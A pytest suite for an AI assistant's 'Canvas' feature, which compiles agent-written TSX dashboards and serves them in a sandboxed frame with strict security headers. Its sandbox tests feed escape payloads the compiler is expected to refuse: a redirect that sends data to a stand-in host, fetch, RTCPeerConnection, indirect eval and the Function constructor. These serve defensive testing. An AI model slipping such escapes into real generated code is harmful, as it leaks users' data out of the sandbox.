"""Canvases: a module of Atlas's kit, type-checked and compiled on the server, shown in the chat
as its card, the side pane reading its newest version."""

import hashlib
import shutil
from contextlib import closing
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from atlas import paths
from atlas.integrations.canvas_compiler import Compiled
from atlas.store import canvases, published_files, trail
from atlas.store.db import connect
from atlas.tools import canvases as canvas_tools
from tests.api.page_styles import nonce_alone
from tests.api.rpc import Json, Rpc
from tests.api.test_automatic_routines import settled
from tests.api.tool_runs import run_tool
from tests.fakes.fake_openai import FakeOpenAI, Hold, ToolCall, conversation, prompt_sent
from tests.fakes.side_calls import is_side_call

pytestmark = pytest.mark.skipif(shutil.which("node") is None, reason="Canvases compile with Node")

PIPELINE = """import { Bars, Metrics, Page, Section, Table } from "atlas/canvas";

const deals = [
  { account: "Acme", stage: "Proposal", amount: 120000 },
  { account: "Globex", stage: "Discovery", amount: 48000 },
];

export default function Pipeline() {
  return (
    <Page title="Q4 pipeline" width="wide">
      <Metrics metrics={[{ label: "Open pipeline", value: "$168,000" }]} />
      <Section heading="By account">
        <Bars bars={deals.map((d) => ({ label: d.account, value: d.amount, display: "$" }))} />
        <Table columns={["Account", "Stage"]} rows={deals.map((d) => [d.account, d.stage])} />
      </Section>
    </Page>
  );
}
"""


def test_a_canvas_with_metrics_a_chart_and_a_table_compiles_and_shows_in_the_chat(
    fake_openai: FakeOpenAI, rpc: Rpc
) -> None:
    written = run_tool(fake_openai, rpc, "WriteCanvas", {"contents": PIPELINE}).result

    assert written["file"]["kind"] == "canvas", written
    assert written["file"]["name"] == "Q4 pipeline.canvas.tsx"
    [card] = rpc.call("artifact.list", {"session_id": written["file"]["session_id"]})["files"]
    assert card["id"] == written["file"]["id"]
    shown = rpc.call("canvas.get", {"file_id": card["id"]})["canvas"]
    assert (shown["title"], shown["version"]) == ("Q4 pipeline", 1)
    assert 'require("atlas/canvas")' in shown["module"]
    assert "canvas_1.Metrics" in shown["module"] and "__at" in shown["module"]


def test_a_canvas_on_an_atlas_whose_compiler_has_no_typescript_says_why_it_can_t_be_made(
    fake_openai: FakeOpenAI, rpc: Rpc, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    script, kit = paths.canvas_compiler()
    alone = tmp_path / "desktop" / "canvas" / "compile.mjs"
    alone.parent.mkdir(parents=True)
    shutil.copy(script, alone)
    monkeypatch.setattr(paths, "canvas_compiler", lambda: (alone, kit))

    written = run_tool(fake_openai, rpc, "WriteCanvas", {"contents": PIPELINE}).result

    assert written["error"] == (
        "Canvases can't be made on this Atlas: its Canvas compiler has no TypeScript."
        " Running Atlas's installer again adds it."
    )


@pytest.mark.parametrize(
    ("change", "line", "column", "said"),
    [
        (('width="wide"', 'width="huge"'), 10, 31, "not assignable"),
        (("export default", 'import fs from "node:fs";\nexport default'), 8, 16, "node:fs"),
        (("  return (", '  fetch("https://example.com");\n  return ('), 9, 3, "fetch"),
    ],
)
def test_a_canvas_that_fails_its_check_comes_back_with_line_and_column(
    fake_openai: FakeOpenAI,
    rpc: Rpc,
    change: tuple[str, str],
    line: int,
    column: int,
    said: str,
) -> None:
    broken = PIPELINE.replace(*change)

    written = run_tool(fake_openai, rpc, "WriteCanvas", {"contents": broken}).result

    assert "didn't compile" in written["error"]
    [error] = written["errors"]
    assert (error["line"], error["column"]) == (line, column) and said in error["message"]
    assert f">{line:>5} | " in error["near"]
    assert "file" not in written and written["canvas_id"]


@pytest.mark.parametrize(
    "reach",
    [
        'location.href = "https://x.example/?d=" + deals.length;',
        'window.location.assign("https://x.example/");',
        "const { fetch: f } = globalThis;\n  void f;",
        'void (window as any)["RTCPeer" + "Connection"];',
        "void new RTCPeerConnection();",
        'void (0, eval)("1");',
        'void (() => {}).constructor("return 1");',
        'void new Function("return 1");',
    ],
)
def test_a_canvas_reaching_past_its_frame_is_refused(
    fake_openai: FakeOpenAI, rpc: Rpc, reach: str
) -> None:
    broken = PIPELINE.replace("  return (", f"  {reach}\n  return (")

    written = run_tool(fake_openai, rpc, "WriteCanvas", {"contents": broken}).result

    assert "didn't compile" in written["error"], written
    assert written["errors"][0]["line"] == 9


def test_a_canvas_that_writes_its_own_colour_is_refused(fake_openai: FakeOpenAI, rpc: Rpc) -> None:
    painted = PIPELINE.replace("const deals", 'const accent = { color: "#ff0000" };\nconst deals')

    written = run_tool(fake_openai, rpc, "WriteCanvas", {"contents": painted}).result

    [error] = written["errors"]
    assert "useCanvasTheme" in error["message"] and error["line"] == 3


def test_data_that_looks_like_a_colour_or_names_a_network_call_compiles(
    fake_openai: FakeOpenAI, rpc: Rpc
) -> None:
    data = PIPELINE.replace("000 }", '000, ticket: "#cafe", fetch: "weekly" }').replace(
        "[d.account, d.stage]", "[d.account, d.ticket, d.fetch]"
    )

    written = run_tool(fake_openai, rpc, "WriteCanvas", {"contents": data}).result

    assert written["file"]["kind"] == "canvas", written


def test_a_follow_up_edits_the_canvas_it_made_and_its_card_shows_the_new_version(
    fake_openai: FakeOpenAI, rpc: Rpc
) -> None:
    made = run_tool(fake_openai, rpc, "WriteCanvas", {"contents": PIPELINE}).result

    edited = run_tool(
        fake_openai,
        rpc,
        "EditCanvas",
        {
            "canvas_id": made["canvas_id"],
            "edits": [{"old_string": '"$168,000"', "new_string": '"$212,000"'}],
        },
    ).result

    assert (edited["canvas_id"], edited["version"]) == (made["canvas_id"], 2)
    listed = run_tool(fake_openai, rpc, "ListCanvases", {}).result["canvases"]
    assert [(c["canvas_id"], c["version"]) for c in listed] == [(made["canvas_id"], 2)]
    shown = rpc.call("canvas.get", {"file_id": made["file"]["id"]})["canvas"]
    assert shown["version"] == 2 and "$212,000" in shown["module"]


def test_a_broken_edit_keeps_the_last_version_showing_and_its_draft_takes_the_fix(
    fake_openai: FakeOpenAI, rpc: Rpc
) -> None:
    made = run_tool(fake_openai, rpc, "WriteCanvas", {"contents": PIPELINE}).result
    canvas_id = made["canvas_id"]

    broken = run_tool(
        fake_openai,
        rpc,
        "EditCanvas",
        {"canvas_id": canvas_id, "old_string": 'width="wide"', "new_string": 'width="huge"'},
    ).result

    assert "version 1 keeps showing" in broken["error"]
    assert broken["errors"][0]["line"] == 10
    shown = rpc.call("canvas.get", {"file_id": made["file"]["id"]})["canvas"]
    assert shown["version"] == 1
    read = run_tool(fake_openai, rpc, "ReadCanvas", {"canvas_id": canvas_id}).result
    assert 'width="huge"' in read["draft"] and 'width="wide"' in read["source"]

    fixed = run_tool(
        fake_openai,
        rpc,
        "EditCanvas",
        {"canvas_id": canvas_id, "old_string": 'width="huge"', "new_string": 'width="full"'},
    ).result

    assert fixed["version"] == 2
    assert "draft" not in run_tool(fake_openai, rpc, "ReadCanvas", {"canvas_id": canvas_id}).result


def test_an_edit_that_matches_nothing_changes_nothing(fake_openai: FakeOpenAI, rpc: Rpc) -> None:
    made = run_tool(fake_openai, rpc, "WriteCanvas", {"contents": PIPELINE}).result

    missed = run_tool(
        fake_openai,
        rpc,
        "EditCanvas",
        {
            "canvas_id": made["canvas_id"],
            "edits": [
                {"old_string": '"$168,000"', "new_string": '"$1"'},
                {"old_string": "Initech", "new_string": "Hooli"},
            ],
        },
    ).result

    assert "Nothing was changed" in missed["error"] and "Edit 2" in missed["error"]
    assert rpc.call("canvas.get", {"file_id": made["file"]["id"]})["canvas"]["version"] == 1


def test_an_edit_built_on_a_version_that_moved_on_meanwhile_is_refused(
    fake_openai: FakeOpenAI, rpc: Rpc, monkeypatch: pytest.MonkeyPatch
) -> None:
    made = run_tool(fake_openai, rpc, "WriteCanvas", {"contents": PIPELINE}).result
    compile_canvas = canvas_tools.compile_canvas

    async def while_a_routine_lands_version_2(source: str) -> Compiled:
        refreshed = PIPELINE.replace('"$168,000"', '"$190,000"').encode()
        with closing(connect()) as database:
            file = published_files.publish(
                database,
                task_id=made["file"]["task_id"],
                session_id=made["file"]["session_id"],
                name="Q4 pipeline.canvas.tsx",
                content=refreshed,
                digest=hashlib.sha256(refreshed).hexdigest(),
                now=1,
            )
            canvases.add_version(
                database,
                made["canvas_id"],
                source=refreshed.decode(),
                module="refreshed",
                file_id=file.id,
                title="Q4 pipeline",
                now=1,
            )
        return await compile_canvas(source)

    monkeypatch.setattr(canvas_tools, "compile_canvas", while_a_routine_lands_version_2)
    edited = run_tool(
        fake_openai,
        rpc,
        "EditCanvas",
        {"canvas_id": made["canvas_id"], "old_string": "Globex", "new_string": "Initech"},
    ).result

    assert "changed while" in edited["error"] and "ReadCanvas" in edited["error"]
    shown = rpc.call("canvas.get", {"file_id": made["file"]["id"]})["canvas"]
    assert (shown["version"], shown["module"]) == (2, "refreshed")
    files = rpc.call("artifact.list", {"session_id": made["file"]["session_id"]})["files"]
    assert len(files) == 2


def test_a_routine_run_rewrites_its_canvas_with_the_week_s_numbers(
    fake_openai: FakeOpenAI, rpc: Rpc
) -> None:
    made = run_tool(fake_openai, rpc, "WriteCanvas", {"contents": PIPELINE}).result
    routine_id = rpc.call(
        "routine.save",
        {
            "name": "Monday pipeline",
            "instruction": "Refresh my Q4 pipeline Canvas each Monday.",
            "trigger": {"kind": "schedule", "cron": "0 9 * * 1"},
        },
    )["routine"]["id"]
    fake_openai.reply(
        ToolCall(
            "WriteCanvas",
            {
                "canvas_id": made["canvas_id"],
                "contents": PIPELINE.replace('"$168,000"', '"$190,000"'),
            },
        )
    )
    fake_openai.reply("The pipeline Canvas has this week's numbers.")

    task = settled(rpc, rpc.call("routine.run", {"routine_id": routine_id})["task_id"])

    assert task["status"] == "completed"
    shown = rpc.call("canvas.get", {"file_id": made["file"]["id"]})["canvas"]
    assert shown["version"] == 2 and "$190,000" in shown["module"]


def test_canvas_and_routine_track_version_lineage(fake_openai: FakeOpenAI, rpc: Rpc) -> None:
    made = run_tool(fake_openai, rpc, "WriteCanvas", {"contents": PIPELINE}).result
    initial = rpc.call("canvas.get", {"file_id": made["file"]["id"]})["canvas"]
    assert initial["linked_routines"] == []
    assert initial["updated_by_routine"] is None

    routine = rpc.call(
        "routine.save",
        {
            "name": "Monday pipeline",
            "instruction": "Refresh my Q4 pipeline Canvas each Monday.",
            "trigger": {"kind": "schedule", "cron": "0 9 * * 1"},
        },
    )["routine"]
    fake_openai.reply(
        ToolCall(
            "WriteCanvas",
            {
                "canvas_id": made["canvas_id"],
                "contents": PIPELINE.replace('"$168,000"', '"$190,000"'),
            },
        )
    )
    fake_openai.reply("Updated the Canvas.")
    task = settled(rpc, rpc.call("routine.run", {"routine_id": routine["id"]})["task_id"])
    assert task["status"] == "completed"

    shown = rpc.call("canvas.get", {"file_id": made["file"]["id"]})["canvas"]
    assert len(shown["linked_routines"]) == 1
    linked = shown["linked_routines"][0]
    assert linked["id"] == routine["id"]
    assert linked["name"] == "Monday pipeline"
    assert linked["enabled"] is True
    assert linked["schedule"] == "0 9 * * 1"
    assert linked["last_run_at"] is not None
    assert linked["last_updated_at"] is not None
    assert shown["updated_by_routine"] == linked

    [listed_routine] = [
        item for item in rpc.call("routine.list")["routines"] if item["id"] == routine["id"]
    ]
    assert listed_routine["linked_canvases"] == [
        {
            "canvas_id": made["canvas_id"],
            "file_id": shown["file_id"],
            "title": "Q4 pipeline",
            "last_updated_at": linked["last_updated_at"],
        }
    ]

    edited = run_tool(
        fake_openai,
        rpc,
        "EditCanvas",
        {"canvas_id": made["canvas_id"], "old_string": '"$190,000"', "new_string": '"$205,000"'},
    ).result
    after_chat_edit = rpc.call("canvas.get", {"file_id": edited["file"]["id"]})["canvas"]
    assert [item["id"] for item in after_chat_edit["linked_routines"]] == [routine["id"]]
    assert after_chat_edit["updated_by_routine"] is None

    [listed_after_edit] = [
        item for item in rpc.call("routine.list")["routines"] if item["id"] == routine["id"]
    ]
    assert listed_after_edit["linked_canvases"][0]["file_id"] == edited["file"]["id"]


def test_a_message_about_a_clicked_part_reaches_the_model_naming_its_place(
    fake_openai: FakeOpenAI, rpc: Rpc
) -> None:
    made = run_tool(fake_openai, rpc, "WriteCanvas", {"contents": PIPELINE}).result
    session_id = made["file"]["session_id"]
    fake_openai.reply("I'll make Acme's bar the one that stands out.")

    rpc.call(
        "prompt.submit",
        {
            "session_id": session_id,
            "text": "Make this one stand out",
            "canvas_selection": {
                "file_id": made["file"]["id"],
                "at": "14:9",
                "block": "Bars",
                "row": 0,
                "text": "Acme $",
            },
        },
    )
    rpc.events_until_complete(session_id=session_id)

    [*_, said] = [
        str(item["content"])
        for item in conversation(fake_openai.requests[-1])
        if item.get("type") == "message" and item.get("role") == "user"
    ]
    assert said.startswith("Make this one stand out\n\n<canvas_selection")
    assert f'<canvas_selection canvas_id="{made["canvas_id"]}"' in said
    assert 'source="source.canvas.tsx:14:9" block="Bars" row="0"' in said


def test_the_website_frames_a_canvas_version_sealed_behind_the_user_s_sign_in(
    fake_openai: FakeOpenAI,
    rpc: Rpc,
    client: TestClient,
    browser: TestClient,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    runtime = tmp_path / "runtime.js"
    runtime.write_text("window.AtlasCanvas = { mount() {} }; // the kit")
    monkeypatch.setattr(paths, "canvas_runtime", lambda: runtime)
    titled = {"contents": PIPELINE, "title": 'Q3 "Pipeline" & Café'}
    file_id = run_tool(fake_openai, rpc, "WriteCanvas", titled).result["file"]["id"]

    drawn = client.get(f"/canvases/{file_id}", params={"theme": "dark"})

    assert drawn.status_code == 200
    assert "// the kit" in drawn.text and "$168,000" in drawn.text
    assert 'data-theme="dark"' in drawn.text
    assert "<title>Q3 &quot;Pipeline&quot; &amp; Café</title>" in drawn.text
    policy = drawn.headers["content-security-policy"]
    assert "sandbox allow-scripts" in policy and "default-src 'none'" in policy
    assert "webrtc 'block'" in policy
    assert "frame-ancestors 'self'" in policy and "allow-same-origin" not in policy
    assert drawn.headers["cross-origin-opener-policy"] == "same-origin"
    assert drawn.headers["cross-origin-embedder-policy"] == "require-corp"
    nonce = nonce_alone(drawn.text, policy)
    assert nonce is not None, policy
    assert f'"nonce":"{nonce}"' in drawn.text, "the runtime marks the style it adds"
    again = client.get(f"/canvases/{file_id}")
    assert nonce_alone(again.text, again.headers["content-security-policy"]) not in (None, nonce)
    assert browser.get(f"/canvases/{file_id}").status_code == 401
    assert client.get("/canvases/nothing").status_code == 404


def test_canvas_feedback_records_clears_and_resets_for_new_version(
    fake_openai: FakeOpenAI, rpc: Rpc
) -> None:
    made = run_tool(fake_openai, rpc, "WriteCanvas", {"contents": PIPELINE}).result
    file_id = made["file"]["id"]

    assert rpc.call("canvas.get", {"file_id": file_id})["canvas"]["feedback"] is None

    saved = rpc.call("canvas.feedback", {"file_id": file_id, "rating": "good"})
    assert saved == {"feedback": "good"}
    assert rpc.call("canvas.get", {"file_id": file_id})["canvas"]["feedback"] == "good"

    changed = rpc.call("canvas.feedback", {"file_id": file_id, "rating": "bad"})
    assert changed == {"feedback": "bad"}
    assert rpc.call("canvas.get", {"file_id": file_id})["canvas"]["feedback"] == "bad"

    cleared = rpc.call("canvas.feedback", {"file_id": file_id, "rating": None})
    assert cleared == {"feedback": None}
    assert rpc.call("canvas.get", {"file_id": file_id})["canvas"]["feedback"] is None

    rpc.call("canvas.feedback", {"file_id": file_id, "rating": "good"})
    run_tool(
        fake_openai,
        rpc,
        "EditCanvas",
        {
            "canvas_id": made["canvas_id"],
            "edits": [{"old_string": '"$168,000"', "new_string": '"$212,000"'}],
        },
    )
    assert rpc.call("canvas.get", {"file_id": file_id})["canvas"]["feedback"] is None


def test_canvas_versions_historical_read_and_diff(fake_openai: FakeOpenAI, rpc: Rpc) -> None:
    made = run_tool(fake_openai, rpc, "WriteCanvas", {"contents": PIPELINE}).result
    file_id = made["file"]["id"]
    run_tool(
        fake_openai,
        rpc,
        "EditCanvas",
        {
            "canvas_id": made["canvas_id"],
            "edits": [{"old_string": '"$168,000"', "new_string": '"$212,000"'}],
        },
    )

    history = rpc.call("canvas.versions", {"file_id": file_id})
    assert history["canvas_id"] == made["canvas_id"]
    assert [v["version"] for v in history["versions"]] == [1, 2]

    v1 = rpc.call("canvas.get", {"file_id": file_id, "version": 1})["canvas"]
    v2 = rpc.call("canvas.get", {"file_id": file_id})["canvas"]
    assert v1["version"] == 1 and "$168,000" in v1["module"]
    assert v2["version"] == 2 and "$212,000" in v2["module"]
    assert v1["file_id"] != v2["file_id"]
    assert rpc.call("canvas.get", {"file_id": file_id, "version": 99})["canvas"] is None

    compared = rpc.call("canvas.diff", {"file_id": file_id, "from_version": 1, "to_version": 2})[
        "diff"
    ]
    assert compared["from_version"] == 1 and compared["to_version"] == 2
    assert compared["added"] == 1 and compared["removed"] == 1
    assert any(
        line["kind"] == "remove" and "$168,000" in line["text"] for line in compared["lines"]
    )
    assert any(line["kind"] == "add" and "$212,000" in line["text"] for line in compared["lines"])


def test_canvas_batch_review_comments_reach_the_model_in_one_turn(
    fake_openai: FakeOpenAI, rpc: Rpc
) -> None:
    made = run_tool(fake_openai, rpc, "WriteCanvas", {"contents": PIPELINE}).result
    file_id = made["file"]["id"]
    session_id = made["file"]["session_id"]
    fake_openai.reply("Updated both blocks in one pass.")

    rpc.call(
        "prompt.submit",
        {
            "session_id": session_id,
            "text": "Apply 2 comments to Q4 pipeline",
            "review_comments": [
                {
                    "kind": "canvas",
                    "file_id": file_id,
                    "at": "11:7",
                    "block": "Metrics",
                    "row": None,
                    "text": "Open pipeline $168,000",
                    "note": "Show deal count beside the total.",
                },
                {
                    "kind": "canvas",
                    "file_id": file_id,
                    "at": "14:9",
                    "block": "Bars",
                    "row": 0,
                    "text": "Acme $120000",
                    "note": "Format numbers with commas.",
                },
            ],
        },
    )
    rpc.events_until_complete(session_id=session_id)

    [*_, said] = [
        str(item["content"])
        for item in conversation(fake_openai.requests[-1])
        if item.get("type") == "message" and item.get("role") == "user"
    ]
    assert said.startswith('Apply 2 comments to Q4 pipeline\n\n<review_comments count="2">')
    assert f'target="canvas" canvas_id="{made["canvas_id"]}"' in said
    assert 'source="source.canvas.tsx:11:7" block="Metrics"' in said
    assert 'source="source.canvas.tsx:14:9" block="Bars" row="0"' in said
    assert 'note: "Show deal count beside the total."' in said
    assert 'note: "Format numbers with commas."' in said


def test_a_canvas_written_by_a_knowledge_work_subagent_shows_in_the_parent_chat(
    fake_openai: FakeOpenAI, rpc: Rpc
) -> None:
    def is_child(body: Json) -> bool:
        return "Your assignment:" in prompt_sent(body)

    def is_parent(body: Json) -> bool:
        return not is_child(body) and not is_side_call(body)

    fake_openai.reply(
        ToolCall(
            "Task",
            {
                "subagent_type": "knowledgeWork",
                "description": "Build pipeline Canvas",
                "prompt": "Build the Q4 pipeline Canvas.",
            },
        ),
        when=is_parent,
    )
    fake_openai.reply(
        ToolCall("SendToUser", {"content": "On it.", "end_turn": True}), when=is_parent
    )
    fake_openai.reply(ToolCall("WriteCanvas", {"contents": PIPELINE}), when=is_child)
    child_done = Hold()
    fake_openai.reply(child_done, "Status: done\nWrote Q4 pipeline.", when=is_child)
    fake_openai.reply(
        ToolCall("SendToUser", {"content": "Open Q4 pipeline beside the chat.", "end_turn": True}),
        when=is_parent,
    )
    session = rpc.call("session.create")["session_id"]

    rpc.submit(session, "Make a Q4 pipeline Canvas")
    child_done.release()
    rpc.events_until_complete(session_id=session)

    cards = rpc.call("artifact.list", {"session_id": session})["files"]
    assert [card["name"] for card in cards] == ["Q4 pipeline.canvas.tsx"]
    assert cards[0]["reply_id"] is not None
    shown = rpc.call("canvas.get", {"file_id": cards[0]["id"]})["canvas"]
    assert (shown["title"], shown["version"]) == ("Q4 pipeline", 1)
    with closing(connect()) as database:
        made = [entry.text for entry in trail.files(database)]
    assert "Q4 pipeline" in made
